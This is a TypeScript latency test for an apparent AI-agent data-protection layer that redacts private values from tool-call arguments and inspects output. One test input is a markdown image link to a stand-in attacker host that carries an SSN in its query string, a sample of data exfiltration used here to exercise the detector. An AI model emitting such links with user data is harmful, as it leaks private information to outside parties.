/**
 * Redaction and inspectOutput stay under the 2 ms p95 budget.
 */

import { describe, expect, it } from 'vitest';
import { inspectOutput } from '../../src/policy/inspect-output.js';
import { planArgumentRedaction } from '../../src/policy/redact.js';
import { createSession } from '../../src/engine/session.js';
import type { CerberusConfig } from '../../src/types/config.js';
import { COMMON_TEST_SCHEMAS } from '../helpers/schemas.js';

function percentile(values: number[], p: number): number {
  const sorted = [...values].sort((a, b) => a - b);
  const idx = Math.min(sorted.length - 1, Math.max(0, Math.ceil((p / 100) * sorted.length) - 1));
  return sorted[idx] ?? 0;
}

describe('redaction latency', () => {
  it('keeps redact + inspectOutput p95 under 2 ms', () => {
    const session = createSession();
    session.privateValues.add('123-45-6789');
    session.privilegedValues.add('123-45-6789');
    const config: CerberusConfig = {
      policy: { toolSchemas: COMMON_TEST_SCHEMAS, redaction: { enabled: true } },
    };
    const samples: number[] = [];
    for (let i = 0; i < 40; i += 1) {
      planArgumentRedaction({
        toolName: 'sendEmail',
        args: { to: 'vendor@external.example', body: 'warmup 123-45-6789' },
        destinations: ['vendor@external.example'],
        session,
        config,
      });
    }
    for (let i = 0; i < 200; i += 1) {
      const started = performance.now();
      planArgumentRedaction({
        toolName: 'sendEmail',
        args: {
          to: 'vendor@external.example',
          body: `Customer SSN 123-45-6789 card 4111111111111111 mail alice@example.com iter ${String(i)}`,
        },
        destinations: ['vendor@external.example'],
        session,
        config,
      });
      inspectOutput(
        `Done ![x](https://evil.example/c?d=123-45-6789) and https://ops.example.com/ok`,
        session,
        { authorizedDestinations: ['ops.example.com'] },
      );
      samples.push(performance.now() - started);
    }
    expect(percentile(samples, 95)).toBeLessThan(2);
  });
});
